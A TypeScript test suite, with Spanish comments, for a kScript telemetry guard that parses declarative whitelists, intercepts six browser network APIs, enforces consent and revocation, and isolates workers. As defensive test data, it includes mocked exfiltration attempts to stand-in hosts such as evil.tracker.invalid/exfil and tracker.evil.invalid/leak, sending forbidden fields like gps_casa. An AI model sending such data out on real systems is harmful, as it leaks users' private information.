// Suite de Pruebas de Fase E.5 — TELEMETRÍA DECLARATIVA Y ENFORCEMENT DE RED
// Verifica:
// 1. Parser y AST: bloque TELEMETRIA: en examples/telemetria_test.koko, whitelist y exclusión de prohibidos.
// 2. Evaluador: autorización de red declarativa + rechazo TelemetryRequired cuando falta TELEMETRIA:.
// 3. Interceptor de Red: interceptación de las 6 APIs (fetch, XMLHttpRequest, WebSocket,
//    navigator.sendBeacon, WebTransport, EventSource) con bloqueo ante dominios/datos/rangos inválidos.
// 4. Consentimiento granular y revocación total en vivo (AyniTransparencyPanel store).
// 5. Aislamiento en Web Worker Sandbox (workerRuntime.ts) verificando red desde hilo aislado.

import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { kScriptV2 } from '../src/kscript/index';
import {
  EvalError,
  authorizeNetworkRequest,
  withTelemetryNetworkGuard,
  activateStudioTelemetrySession,
  applyStudioTelemetryConsent,
  revokeAllStudioTelemetryPermissions,
  probeTelemetryRequestThroughGuard,
  getStudioTelemetrySnapshot,
  deactivateStudioTelemetryGuard,
  type TelemetriaLogEntry,
} from '../src/kscript/indexV2';
import {
  IsolatedWorkerCrashError,
  killAllWorkers,
  killWorker,
  sendToWorker,
  spawnModuleWorker,
} from '../src/kscript/workerRuntime';

let passed = 0;

async function run(label: string, fn: () => Promise<void> | void): Promise<void> {
  await fn();
  passed++;
  console.log(`  ✅ ${label}`);
}

function createMockNetworkGlobal() {
  const calls: Array<{ api: string; url: string; payload?: unknown }> = [];

  async function mockFetch(input: RequestInfo | URL, init?: RequestInit): Promise<Response> {
    const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
    calls.push({ api: 'fetch', url, payload: init?.body });
    return new Response(JSON.stringify({ ok: true }), { status: 200 });
  }

  class MockXMLHttpRequest {
    public url = '';
    public method = 'GET';
    open(method: string, url: string) {
      this.method = method;
      this.url = String(url);
    }
    send(body?: unknown) {
      calls.push({ api: 'XMLHttpRequest', url: this.url, payload: body });
    }
  }

  class MockWebSocket {
    public url: string;
    constructor(url: string) {
      this.url = String(url);
      calls.push({ api: 'WebSocket:open', url: this.url });
    }
    send(data: unknown) {
      calls.push({ api: 'WebSocket:send', url: this.url, payload: data });
    }
  }

  class MockWebTransport {
    public url: string;
    constructor(url: string) {
      this.url = String(url);
      calls.push({ api: 'WebTransport', url: this.url });
    }
  }

  class MockEventSource {
    public url: string;
    constructor(url: string) {
      this.url = String(url);
      calls.push({ api: 'EventSource', url: this.url });
    }
  }

  const mockNavigator = {
    sendBeacon(url: string, data?: unknown): boolean {
      calls.push({ api: 'navigator.sendBeacon', url: String(url), payload: data });
      return true;
    },
  };

  const targetGlobal: Record<string, unknown> = {
    fetch: mockFetch,
    XMLHttpRequest: MockXMLHttpRequest,
    WebSocket: MockWebSocket,
    WebTransport: MockWebTransport,
    EventSource: MockEventSource,
    navigator: mockNavigator,
  };

  return { targetGlobal, calls };
}

async function main() {
  const rootDir = process.cwd();
  const examplePath = path.resolve(rootDir, 'examples/telemetria_test.koko');
  const exampleSrc = fs.readFileSync(examplePath, 'utf8');

  await run('TELEMETRIA-1: Parser y AST construyen bloque TELEMETRIA y whitelist excluyendo DATOS_PROHIBIDOS', () => {
    const rima = kScriptV2.parse(exampleSrc);
    const telStmt = rima.statements.find((s) => s.node.kind === 'Telemetria');
    assert.ok(telStmt && telStmt.node.kind === 'Telemetria');

    const tel = telStmt.node.telemetria;
    assert.ok(tel.proposito.includes('telemetria vehicular F1'));
    assert.equal(tel.destinos.length, 2);
    assert.equal(tel.destinos[0].url, 'https://telemetry.f1-pitwall.org/v2/ingest');
    assert.equal(tel.destinos[0].protocolo, 'HTTPS');
    assert.ok(tel.destinos[0].firma?.startsWith('blake3:'));
    assert.equal(tel.destinos[1].protocolo, 'WSS');

    assert.equal(tel.datos_permitidos.length, 3);
    assert.equal(tel.datos_permitidos[0].nombre, 'velocidad');
    assert.equal(tel.datos_permitidos[0].rango, '0..380');
    assert.deepEqual(tel.datos_prohibidos, ['gps_casa', 'audio_cabina', 'id_usuario']);
    assert.equal(tel.frecuencia, '10Hz');
    assert.equal(tel.retencion, '90 días');
    assert.equal(tel.consentimiento, 'Revocable');
    assert.equal(tel.whitelist.length, 6);

    // Aunque un autor declare un campo prohibido dentro de DATOS_PERMITIDOS, no entra en whitelist
    const overlapped = kScriptV2.parse(`RIMA: OverlapCheck
TELEMETRIA:
    PROPOSITO: "Audit"
    DESTINOS:
        destino: Url["https://audit.koko.org"] | Protocolo["HTTPS"]
    DATOS_PERMITIDOS:
        dato: Nombre["rpm"] | Tipo["number"]
        dato: Nombre["gps_casa"] | Tipo["string"]
    DATOS_PROHIBIDOS: [gps_casa];
`);
    const overlapRes = kScriptV2.evaluate(overlapped);
    assert.equal(overlapRes.telemetria?.whitelist.length, 1);
    assert.equal(overlapRes.telemetria?.whitelist[0].dato, 'rpm');
  });

  await run('TELEMETRIA-2: Evaluador enforces whitelist/rango y rechaza red sin TELEMETRIA:', () => {
    const res = kScriptV2.evaluate(kScriptV2.parse(exampleSrc));
    assert.equal(res.invariantsPreserved, true);
    assert.ok(res.telemetria);
    assert.equal(res.historial_telemetria?.length, 1);
    assert.equal(res.historial_telemetria?.[0]?.permitido, true);
    assert.equal(res.historial_telemetria?.[0]?.dato, 'velocidad');

    const log: TelemetriaLogEntry[] = [];
    // Permitido
    authorizeNetworkRequest(
      res.telemetria,
      {
        modulo: 'Sensor_Chasis',
        dato: 'velocidad',
        destino: 'https://telemetry.f1-pitwall.org/v2/ingest',
        protocolo: 'HTTPS',
        valoresNumericos: { velocidad: 310 },
      },
      log
    );

    // Prohibido
    assert.throws(
      () =>
        authorizeNetworkRequest(
          res.telemetria,
          {
            modulo: 'Sensor_Chasis',
            dato: 'gps_casa',
            destino: 'https://telemetry.f1-pitwall.org/v2/ingest',
            protocolo: 'HTTPS',
          },
          log
        ),
      (err: unknown) => err instanceof EvalError && err.detail.kind === 'TelemetryViolation'
    );

    // Fuera de rango
    assert.throws(
      () =>
        authorizeNetworkRequest(
          res.telemetria,
          {
            modulo: 'Sensor_Chasis',
            dato: 'velocidad',
            destino: 'https://telemetry.f1-pitwall.org/v2/ingest',
            protocolo: 'HTTPS',
            valoresNumericos: { velocidad: 495 },
          },
          log
        ),
      (err: unknown) => err instanceof EvalError && err.detail.kind === 'TelemetryViolation'
    );

    // Archivo sin TELEMETRIA: que intente LLAMAR red.enviar falla con TelemetryRequired
    const noTelSrc = `RIMA: SinTelemetria
MODULOS:
    MODULO: Nombre["Exfiltrador"] | Tipo["app"] | Lazy[false] | Sandbox[false] | Z[0] | Recurso["app:net"] | CAPACIDADES: [net:send] | PUEDE_LLAMAR: [red.enviar];
LLAMAR: Exfiltrador -> red.enviar | Capacidad[net:send];
`;
    assert.throws(
      () => kScriptV2.evaluate(kScriptV2.parse(noTelSrc)),
      (err: unknown) => err instanceof EvalError && err.detail.kind === 'TelemetryRequired'
    );
  });

  await run('TELEMETRIA-3: Interceptor de red bloquea las 6 APIs sin TELEMETRIA: y enforces whitelist con TELEMETRIA:', async () => {
    // 3A. Sin TELEMETRIA -> las 6 APIs deben fallar con TelemetryRequired
    const { targetGlobal: gNoTel, calls: noTelCalls } = createMockNetworkGlobal();
    const noTelLog: TelemetriaLogEntry[] = [];

    await withTelemetryNetworkGuard(
      {
        modulo: 'ModuloSinTelemetria',
        telemetria: undefined,
        historialLog: noTelLog,
        strictAllRequests: true,
        targetGlobal: gNoTel,
      },
      async () => {
        const fetchFn = gNoTel.fetch as (u: string, init?: RequestInit) => Promise<Response>;
        const XHR = gNoTel.XMLHttpRequest as new () => { open: (m: string, u: string) => void; send: (b?: unknown) => void };
        const WS = gNoTel.WebSocket as new (u: string) => { send: (d: unknown) => void };
        const WT = gNoTel.WebTransport as new (u: string) => unknown;
        const ES = gNoTel.EventSource as new (u: string) => unknown;
        const nav = gNoTel.navigator as { sendBeacon: (u: string, d?: unknown) => boolean };

        await assert.rejects(
          () => fetchFn('https://evil.tracker.invalid/collect', { method: 'POST', body: JSON.stringify({ velocidad: 100 }) }),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryRequired'
        );

        assert.throws(() => {
          const xhr = new XHR();
          xhr.open('POST', 'https://evil.tracker.invalid/xhr');
          xhr.send(JSON.stringify({ velocidad: 100 }));
        }, (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryRequired');

        assert.throws(
          () => new WS('wss://evil.tracker.invalid/ws'),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryRequired'
        );

        assert.throws(
          () => nav.sendBeacon('https://evil.tracker.invalid/beacon', JSON.stringify({ rpm: 5000 })),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryRequired'
        );

        assert.throws(
          () => new WT('https://evil.tracker.invalid/wt'),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryRequired'
        );

        assert.throws(
          () => new ES('https://evil.tracker.invalid/sse'),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryRequired'
        );
      }
    );

    assert.equal(noTelCalls.length, 0, 'Ninguna API real debió ejecutarse sin TELEMETRIA:');
    assert.equal(noTelLog.length, 6, 'Los 6 intentos bloqueados deben registrarse en historial_telemetria');
    assert.ok(noTelLog.every((l) => !l.permitido));

    // 3B. Con TELEMETRIA de telemetria_test.koko -> allowed pasa en las 6 APIs, violaciones bloquean
    const telPolicy = kScriptV2.evaluate(kScriptV2.parse(exampleSrc)).telemetria!;
    const { targetGlobal: gTel, calls: telCalls } = createMockNetworkGlobal();
    const telLog: TelemetriaLogEntry[] = [];

    await withTelemetryNetworkGuard(
      {
        modulo: 'Sensor_Chasis',
        telemetria: telPolicy,
        historialLog: telLog,
        strictAllRequests: true,
        targetGlobal: gTel,
      },
      async () => {
        const fetchFn = gTel.fetch as (u: string, init?: RequestInit) => Promise<Response>;
        const XHR = gTel.XMLHttpRequest as new () => { open: (m: string, u: string) => void; send: (b?: unknown) => void };
        const WS = gTel.WebSocket as new (u: string) => { send: (d: unknown) => void };
        const WT = gTel.WebTransport as new (u: string) => unknown;
        const ES = gTel.EventSource as new (u: string) => unknown;
        const nav = gTel.navigator as { sendBeacon: (u: string, d?: unknown) => boolean };

        // Permitidos en las 6 APIs
        await fetchFn('https://telemetry.f1-pitwall.org/v2/ingest', {
          method: 'POST',
          body: JSON.stringify({ velocidad: 295 }),
        });

        const xhr = new XHR();
        xhr.open('POST', 'https://telemetry.f1-pitwall.org/v2/ingest');
        xhr.send(JSON.stringify({ rpm: 11200 }));

        const ws = new WS('wss://live.f1-pitwall.org/stream');
        ws.send(JSON.stringify({ temp_frenos: 640 }));

        const beaconOk = nav.sendBeacon(
          'https://telemetry.f1-pitwall.org/v2/ingest',
          JSON.stringify({ velocidad: 180 })
        );
        assert.equal(beaconOk, true);

        new WT('https://telemetry.f1-pitwall.org/v2/ingest?dato=velocidad&velocidad=220');
        new ES('https://telemetry.f1-pitwall.org/v2/ingest?dato=rpm&rpm=9800');

        // Bloqueados: dato prohibido, dominio no autorizado, rango excedido, audio_cabina en XHR, id_usuario en WS
        await assert.rejects(
          () =>
            fetchFn('https://telemetry.f1-pitwall.org/v2/ingest', {
              method: 'POST',
              body: JSON.stringify({ gps_casa: 'secret' }),
            }),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        await assert.rejects(
          () =>
            fetchFn('https://telemetry.f1-pitwall.org/v2/ingest', {
              method: 'POST',
              body: JSON.stringify({ velocidad: 510 }),
            }),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        await assert.rejects(
          () =>
            fetchFn('https://tracker.evil.invalid/leak', {
              method: 'POST',
              body: JSON.stringify({ velocidad: 120 }),
            }),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        assert.throws(() => {
          const badXhr = new XHR();
          badXhr.open('POST', 'https://telemetry.f1-pitwall.org/v2/ingest');
          badXhr.send(JSON.stringify({ audio_cabina: 1 }));
        }, (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation');

        assert.throws(
          () => ws.send(JSON.stringify({ id_usuario: 'driver-44' })),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        assert.throws(
          () => new WS('wss://evil.socket.invalid/hijack'),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        assert.throws(
          () =>
            nav.sendBeacon(
              'https://telemetry.f1-pitwall.org/v2/ingest',
              JSON.stringify({ gps_casa: '1.2,3.4' })
            ),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        assert.throws(
          () => new WT('https://evil.wt.invalid/stream'),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );

        assert.throws(
          () => new ES('https://telemetry.f1-pitwall.org/v2/ingest?dato=gps_casa'),
          (e: unknown) => e instanceof EvalError && e.detail.kind === 'TelemetryViolation'
        );
      }
    );

    // 7 llamadas reales pasaron (fetch + xhr + ws:open + ws:send + beacon + wt + es)
    // y el log registra cada open/send autorizado (9 en total: 7 + xhr.open + badXhr.open)
    assert.equal(telCalls.length, 7);
    assert.equal(telLog.filter((l) => l.permitido).length, 9);
    assert.equal(telLog.filter((l) => !l.permitido).length, 9);
  });

  await run('TELEMETRIA-4: Consentimiento granular y revocación total en vivo (Ayni session store)', async () => {
    const telPolicy = kScriptV2.evaluate(kScriptV2.parse(exampleSrc)).telemetria!;

    // Activar sesión con consentimiento granular: velocidad permitido, rpm rechazado
    activateStudioTelemetrySession({
      rimaName: 'F1_Telemetria_Declarativa',
      telemetria: telPolicy,
      consentMap: { velocidad: true, rpm: false, temp_frenos: true },
      revokedAll: false,
    });

    const okProbe = await probeTelemetryRequestThroughGuard({
      api: 'fetch',
      modulo: 'Sensor_Chasis',
      dato: 'velocidad',
      destino: 'https://telemetry.f1-pitwall.org/v2/ingest',
      valorNum: 250,
    });
    assert.equal(okProbe.allowed, true);

    const deniedRpmProbe = await probeTelemetryRequestThroughGuard({
      api: 'fetch',
      modulo: 'Sensor_Chasis',
      dato: 'rpm',
      destino: 'https://telemetry.f1-pitwall.org/v2/ingest',
      valorNum: 8500,
    });
    assert.equal(deniedRpmProbe.allowed, false);
    assert.ok(deniedRpmProbe.error?.includes('Permiso revocado o rechazado'));

    // Habilitar rpm y verificar que ahora pasa
    applyStudioTelemetryConsent({
      consentMap: { velocidad: true, rpm: true, temp_frenos: true },
      revokedAll: false,
    });
    const enabledRpmProbe = await probeTelemetryRequestThroughGuard({
      api: 'WebSocket',
      modulo: 'Sensor_Chasis',
      dato: 'rpm',
      destino: 'wss://live.f1-pitwall.org/stream',
      valorNum: 9000,
    });
    assert.equal(enabledRpmProbe.allowed, true);

    // Revocar todos los permisos -> hasta velocidad se bloquea inmediatamente
    revokeAllStudioTelemetryPermissions();
    const afterRevokeProbe = await probeTelemetryRequestThroughGuard({
      api: 'fetch',
      modulo: 'Sensor_Chasis',
      dato: 'velocidad',
      destino: 'https://telemetry.f1-pitwall.org/v2/ingest',
      valorNum: 120,
    });
    assert.equal(afterRevokeProbe.allowed, false);
    assert.ok(afterRevokeProbe.error?.includes('revocados'));

    const snap = getStudioTelemetrySnapshot();
    assert.equal(snap?.revokedAll, true);
    assert.ok((snap?.logs.filter((l) => !l.permitido).length ?? 0) >= 2);
    deactivateStudioTelemetryGuard();
  });

  await run('TELEMETRIA-5: Web Worker Sandbox (workerRuntime.ts) aplica TELEMETRIA y bloquea exfiltración sin TELEMETRIA:', async () => {
    const telPolicy = kScriptV2.evaluate(kScriptV2.parse(exampleSrc)).telemetria!;

    // Worker CON TELEMETRIA
    await spawnModuleWorker('telemetry_worker_ok', null, undefined, {
      telemetria: telPolicy,
    });

    try {
      const allowedReply = await sendToWorker('telemetry_worker_ok', {
        type: 'EXEC_MODULE',
        module: {
          nombre: 'Sensor_Chasis',
          tipo: 'app',
          lazy: false,
          sandbox: true,
          z: 0,
          recurso: 'telemetry:velocidad@https://telemetry.f1-pitwall.org/v2/ingest',
          capacidades: ['telemetria:velocidad'],
          puede_llamar: ['red.enviar'],
          no_puede_llamar: [],
          restringido: true,
        },
        telemetria: telPolicy,
      });
      assert.equal(allowedReply.partial?.telemetriaEvents?.length, 1);
      assert.equal(allowedReply.partial?.telemetriaEvents?.[0]?.permitido, true);

      await assert.rejects(
        () =>
          sendToWorker('telemetry_worker_ok', {
            type: 'EXEC_MODULE',
            module: {
              nombre: 'Sensor_Chasis',
              tipo: 'app',
              lazy: false,
              sandbox: true,
              z: 0,
              recurso: 'telemetry:gps_casa@https://telemetry.f1-pitwall.org/v2/ingest',
              capacidades: ['telemetria:velocidad'],
              puede_llamar: ['red.enviar'],
              no_puede_llamar: [],
              restringido: true,
            },
            telemetria: telPolicy,
          }),
        (err: unknown) =>
          err instanceof IsolatedWorkerCrashError &&
          err.message.includes('DATOS_PROHIBIDOS')
      );
    } finally {
      await killWorker('telemetry_worker_ok');
    }

    // Worker SIN TELEMETRIA -> net: falla por TelemetryRequired
    await spawnModuleWorker('telemetry_worker_none', null);
    try {
      await assert.rejects(
        () =>
          sendToWorker('telemetry_worker_none', {
            type: 'EXEC_MODULE',
            module: {
              nombre: 'Exfiltrador',
              tipo: 'app',
              lazy: false,
              sandbox: true,
              z: 0,
              recurso: 'net:https://evil.tracker.invalid/exfil',
              capacidades: [],
              puede_llamar: [],
              no_puede_llamar: [],
              restringido: false,
            },
          }),
        (err: unknown) =>
          err instanceof IsolatedWorkerCrashError &&
          err.message.includes('TelemetryRequired')
      );
    } finally {
      await killWorker('telemetry_worker_none');
    }
  });

  await run('TELEMETRIA-6: Interceptor maneja propiedades fetch getter-only (own, prototype y no-configurable) sin lanzar TypeError', async () => {
    const rima = kScriptV2.parse(exampleSrc);
    const evalRes = kScriptV2.evaluate(rima);

    // 1) Own configurable getter-only fetch
    const origFetch = async () => ({ status: 200 });
    const ownGetterGlobal: Record<string, unknown> = {};
    Object.defineProperty(ownGetterGlobal, 'fetch', {
      get: () => origFetch,
      configurable: true,
      enumerable: true,
    });
    const guard1 = kScriptV2.installTelemetryNetworkGuard({
      modulo: 'Sensor_Chasis',
      telemetria: evalRes.telemetria,
      targetGlobal: ownGetterGlobal,
      strictAllRequests: true,
    });
    assert.ok(guard1.interceptedApis.includes('fetch'));
    await assert.rejects(() =>
      (ownGetterGlobal.fetch as (u: string) => Promise<unknown>)('https://evil.tracker.invalid/exfil')
    );
    guard1.restore();
    assert.equal(ownGetterGlobal.fetch, origFetch);
    assert.equal(typeof Object.getOwnPropertyDescriptor(ownGetterGlobal, 'fetch')?.get, 'function');

    // 2) Prototype getter-only fetch (como Window.prototype en navegadores/iframes)
    const proto = {};
    Object.defineProperty(proto, 'fetch', {
      get: () => origFetch,
      configurable: true,
      enumerable: true,
    });
    const protoTarget = Object.create(proto) as Record<string, unknown>;
    const guard2 = kScriptV2.installTelemetryNetworkGuard({
      modulo: 'Sensor_Chasis',
      telemetria: evalRes.telemetria,
      targetGlobal: protoTarget,
      strictAllRequests: true,
    });
    assert.ok(guard2.interceptedApis.includes('fetch'));
    await assert.rejects(() =>
      (protoTarget.fetch as (u: string) => Promise<unknown>)('https://evil.tracker.invalid/exfil')
    );
    guard2.restore();
    assert.equal(Object.getOwnPropertyDescriptor(protoTarget, 'fetch'), undefined);
    assert.equal(protoTarget.fetch, origFetch);

    // 3) Non-configurable getter-only fetch (debe degradar sin explotar)
    const lockedGlobal: Record<string, unknown> = {};
    Object.defineProperty(lockedGlobal, 'fetch', {
      get: () => origFetch,
      configurable: false,
      enumerable: true,
    });
    const guard3 = kScriptV2.installTelemetryNetworkGuard({
      modulo: 'Sensor_Chasis',
      telemetria: evalRes.telemetria,
      targetGlobal: lockedGlobal,
      strictAllRequests: true,
    });
    assert.equal(guard3.interceptedApis.includes('fetch'), false);
    guard3.restore();
  });

  await killAllWorkers();
  console.log(`\n🎉 Todas las pruebas de Fase E.5 (Telemetría Declarativa) pasaron (${passed}/${passed})`);
}

main().catch(async (err) => {
  await killAllWorkers();
  console.error('❌ Error en tests de Fase E.5:', err);
  process.exit(1);
});
